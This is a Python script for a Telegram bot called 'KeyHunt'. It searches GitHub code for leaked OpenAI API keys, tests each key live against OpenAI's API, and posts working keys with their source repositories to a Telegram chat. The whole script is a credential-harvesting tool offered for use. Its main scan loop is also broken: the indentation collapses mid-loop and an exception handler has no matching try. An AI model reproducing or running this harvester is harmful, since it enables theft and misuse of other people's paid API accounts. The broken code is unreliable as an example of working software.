#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import re
import sys
import fcntl
import asyncio
import sqlite3
import requests
from datetime import datetime, timezone
from concurrent.futures import ThreadPoolExecutor
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ApplicationBuilder, ContextTypes, CommandHandler, CallbackQueryHandler

# --- ЗАЩИТА ОТ ДУБЛИКАТОВ ---
LOCK_FILE = "/tmp/keyhunt_bot.lock"
try:
    _lock_fd = open(LOCK_FILE, "w")
    fcntl.flock(_lock_fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
    _lock_fd.write(str(os.getpid()))
    _lock_fd.flush()
except BlockingIOError:
    sys.exit(0)
except:
    pass

# --- КОНФИГ ---
GH_TOKEN = os.environ.get("GITHUB_TOKEN")
TG_TOKEN = os.environ.get("TG_TOKEN")
DB_PATH = "keyhunt.sqlite3"

PATTERNS = [
    # Project API key: sk-proj-...
    ("proj", re.compile(r"\bsk-proj-[A-Za-z0-9_\-]{40,250}")),
    
    # Обычный ключ: sk- + ~51 символ (буквы, цифры, _, -)
    ("legacy", re.compile(r"\bsk-[A-Za-z0-9_\-]{45,60}\b")),
    
    # Сервисный аккаунт: sk-svcacct-...
    ("svc", re.compile(r"\bsk-svcacct-[A-Za-z0-9_\-]{40,250}")),
    
    # Админ ключ: sk-admin-...
    ("admin", re.compile(r"\bsk-admin-[A-Za-z0-9_\-]{40,250}")),
    
    # Сессионный ключ (новый формат 2024-2025)
    ("session", re.compile(r"\bsk-sess-[A-Za-z0-9_\-]{40,250}")),
    
    # Организационный ключ
    ("org", re.compile(r"\bsk-org-[A-Za-z0-9_\-]{40,250}")),
]

QUERIES = [
    '"sk-proj-" in:file',
    '"sk-svcacct-" in:file',
    '"sk-admin-" in:file',
    '"sk-sess-" in:file',
    '"sk-org-" in:file',
    'filename:.env "OPENAI_API_KEY"',
    'filename:.env.production "OPENAI_API_KEY"',
    'filename:.env.local "OPENAI_API_KEY"',
    'filename:config.json "sk-" "openai"',
    'filename:settings.py "OPENAI_API_KEY"',
    '"OPENAI_API_KEY=sk-" in:file',
    '"openai_api_key" "sk-" in:file',
]

PLACEHOLDER = re.compile(r"(xxxx|your|example|placeholder|changeme|abcdef123|test|demo|sample)", re.I)

# --- БД ---
def init_db():
    conn = sqlite3.connect(DB_PATH)
    conn.execute("""CREATE TABLE IF NOT EXISTS keys (
        key TEXT PRIMARY KEY, kind TEXT, repo TEXT, path TEXT, url TEXT,
        status TEXT, detail TEXT, found_at TEXT
    )""")
    conn.execute("""CREATE TABLE IF NOT EXISTS checked_keys (
        key TEXT PRIMARY KEY, status TEXT, checked_at TEXT
    )""")
    conn.commit()
    return conn

db = init_db()

# --- КЭШ ---
checked_cache = {}
def load_cache():
    try:
        for key, status in db.execute("SELECT key, status FROM checked_keys").fetchall():
            checked_cache[key] = status
    except: pass
load_cache()

# --- ПРОВЕРКА КЛЮЧА ---
executor = ThreadPoolExecutor(max_workers=20)

def check_openai_key(key: str):
    if key in checked_cache:
        return checked_cache[key]
    
    headers = {"Authorization": f"Bearer {key}"}
    try:
        r = requests.get("https://api.openai.com/v1/models", headers=headers, timeout=10)
        if r.status_code == 200: status = "VALID"
        elif r.status_code == 401: status = "DEAD"
        elif r.status_code == 429: status = "VALID"
        else: status = "UNKNOWN"
    except:
        status = "ERROR"
    
    checked_cache[key] = status
    try:
        db.execute("INSERT OR REPLACE INTO checked_keys VALUES (?,?,?)",
                  (key, status, datetime.now(timezone.utc).isoformat()))
        db.commit()
    except: pass
    
    return status

# --- ФЛАГИ ---
is_running = False
cycle_count = 0
total_found = 0
NOTIFY_CHAT_ID = None
scan_task = None

# --- ФОНОВЫЙ ПОИСК (ИСПРАВЛЕННЫЙ) ---
async def background_scan(context: ContextTypes.DEFAULT_TYPE, chat_id: int):
    global is_running, cycle_count, total_found
    
    test_headers = {
        "Authorization": f"token {GH_TOKEN}", 
        "Accept": "application/vnd.github.v3.text-match+json"  # ВАЖНО: запрашиваем text_matches
    }
    
    while is_running:
        cycle_count += 1
        await context.bot.send_message(chat_id, f"🔄 <b>Цикл #{cycle_count}</b> запущен...", parse_mode="HTML")
        
        cycle_found = 0
        total_items = 0
        total_snippets = 0
        
        for query in QUERIES:
            if not is_running:
                break
            
            try:
                # ГЛАВНОЕ ИСПРАВЛЕНИЕ: добавлен параметр text_match=true
                r = requests.get(
                    "https://api.github.com/search/code",
                    params={
                        "q": query, 
                        "per_page": 30, 
                        "page": 1,
                        "text_match": "true"  # ← ЭТО КЛЮЧЕВОЕ!
                    },
                    headers=test_headers,
                    timeout=15
                )
                
                if r.status_code == 403:
                    await asyncio.sleep(60)
                    continue
                    
                if r.status_code != 200:
                    continue
                
                items = r.json().get("items", [])
                total_items += len(items)
                
                for item in items:
                    if not is_running:
                        break
                    
                    # Теперь text_matches будет заполнен
                    text_matches = item.get("text_matches", [])
                    total_snippets += len(text_matches)
                    
                    for match in text_matches:
    fragment = match.get("fragment", "")
    
    for kind, pattern in PATTERNS:
        for m in pattern.finditer(fragment):
            key = m.group(0)
            
            # Логируем ВСЕ найденные ключи для отладки
            if PLACEHOLDER.search(key):
                # Отправляем отфильтрованные тоже, но с пометкой
                await context.bot.send_message(
                    chat_id, 
                    f"🚫 <b>Отфильтрован [{kind}]</b>\n<code>{key}</code>\nПричина: PLACEHOLDER",
                    parse_mode="HTML"
                )
                continue
            
            if db.execute("SELECT 1 FROM keys WHERE key=?", (key,)).fetchone():
                continue
            
            status = check_openai_key(key)
            
            # Логируем даже DEAD ключи
            if status == "DEAD":
                await context.bot.send_message(
                    chat_id,
                    f"❌ <b>Мертвый ключ [{kind}]</b>\n<code>{key}</code>",
                    parse_mode="HTML"
                )
            
            if status == "VALID":
                cycle_found += 1
                total_found += 1
                
                msg = (
                    f"✅ <b>РАБОЧИЙ КЛЮЧ [{kind.upper()}]</b>\n\n"
                    f"<code>{key}</code>\n\n"
                    f"📂 {item['repository']['full_name']}\n"
                    f"📄 {item['path']}\n"
                    f"<a href='{item['html_url']}'>GitHub</a>"
                )
                await context.bot.send_message(chat_id, msg, parse_mode="HTML")
                
                db.execute("INSERT OR IGNORE INTO keys VALUES (?,?,?,?,?,?,?,?)",
                    (key, kind, item['repository']['full_name'], 
                     item['path'], item['html_url'], status, "ok", 
                     datetime.now(timezone.utc).isoformat()))
                db.commit()
                await asyncio.sleep(2)
                
            except Exception as e:
                pass
        
        # Отчет с отладочной информацией
        await context.bot.send_message(
            chat_id, 
            f"🏁 <b>Цикл #{cycle_count} завершен</b>\n"
            f"📄 Файлов найдено: {total_items}\n"
            f"📝 Сниппетов: {total_snippets}\n"
            f"🔑 Ключей в цикле: {cycle_found}\n"
            f"📊 Всего за сессию: {total_found}\n"
            f"💤 Следующий цикл через 5 минут...",
            parse_mode="HTML"
        )
        
        for _ in range(300):
            if not is_running:
                break
            await asyncio.sleep(1)

# --- КОМАНДЫ ---
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global NOTIFY_CHAT_ID, is_running, scan_task
    
    NOTIFY_CHAT_ID = update.message.chat_id
    
    keyboard = [
        [InlineKeyboardButton("▶️ Запустить", callback_data="start_scan")],
        [InlineKeyboardButton("⏸ Остановить", callback_data="stop_scan")],
        [InlineKeyboardButton("📊 Статистика", callback_data="stats")],
    ]
    
    status = "🟢 РАБОТАЕТ" if is_running else "🔴 ОСТАНОВЛЕН"
    
    await update.message.reply_text(
        f"🤖 <b>KeyHunt Bot</b>\n\n"
        f"Статус: {status}\n"
        f"Циклов пройдено: {cycle_count}\n"
        f"Ключей найдено: {total_found}\n\n"
        f"Бот будет искать ключи 24/7 и скидывать их сюда.",
        reply_markup=InlineKeyboardMarkup(keyboard),
        parse_mode="HTML"
    )

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global is_running, NOTIFY_CHAT_ID, scan_task
    
    query = update.callback_query
    await query.answer()
    
    if query.data == "start_scan":
        if is_running:
            await query.edit_message_text("⚠️ <b>Поиск уже запущен!</b>", parse_mode="HTML")
            return
        
        is_running = True
        NOTIFY_CHAT_ID = query.message.chat_id
        await query.edit_message_text("▶️ <b>Поиск запущен!</b>\nБот ищет ключи в фоне...", parse_mode="HTML")
        
        scan_task = context.application.create_task(background_scan(context, NOTIFY_CHAT_ID))
        
    elif query.data == "stop_scan":
        is_running = False
        if scan_task:
            scan_task.cancel()
        await query.edit_message_text("⏸ <b>Поиск остановлен.</b>\nНажми /start чтобы продолжить.", parse_mode="HTML")
        
    elif query.data == "stats":
        stats = db.execute("SELECT status, COUNT(*) FROM keys GROUP BY status").fetchall()
        stats_text = "\n".join([f"{s[0]}: {s[1]}" for s in stats])
        await query.edit_message_text(
            f"📊 <b>Статистика</b>\n\n"
            f"Циклов: {cycle_count}\n"
            f"Всего ключей: {total_found}\n\n"
            f"{stats_text}",
            parse_mode="HTML"
        )

# --- ЗАПУСК ---
if __name__ == "__main__":
    if not GH_TOKEN or not TG_TOKEN:
        print("❌ Укажите GITHUB_TOKEN и TG_TOKEN!")
        exit(1)
    
    app = ApplicationBuilder().token(TG_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CallbackQueryHandler(button_handler))
    
    port = int(os.environ.get("PORT", 8080))
    
    try:
        import urllib.request, json
        req = urllib.request.Request("http://169.254.169.254/metadata/v1/services/self")
        req.add_header("Metadata-Flavor", "Google")
        with urllib.request.urlopen(req, timeout=3) as resp:
            meta = json.loads(resp.read())
            domain = meta.get("domains", [])[0].get("domain")
    except:
        domain = os.environ.get("RAILWAY_PUBLIC_DOMAIN")
    
    if not domain:
        print("❌ Домен не найден!")
        exit(1)

    url_path = f"/wh_{TG_TOKEN.split(':')[0]}"
    webhook_url = f"https://{domain}{url_path}"
    
    print(f"🌐 Webhook: {webhook_url}")
    
    app.run_webhook(
        listen="0.0.0.0",
        port=port,
        url_path=url_path,
        webhook_url=webhook_url,
        drop_pending_updates=True,
        allowed_updates=["message", "callback_query"]
    )
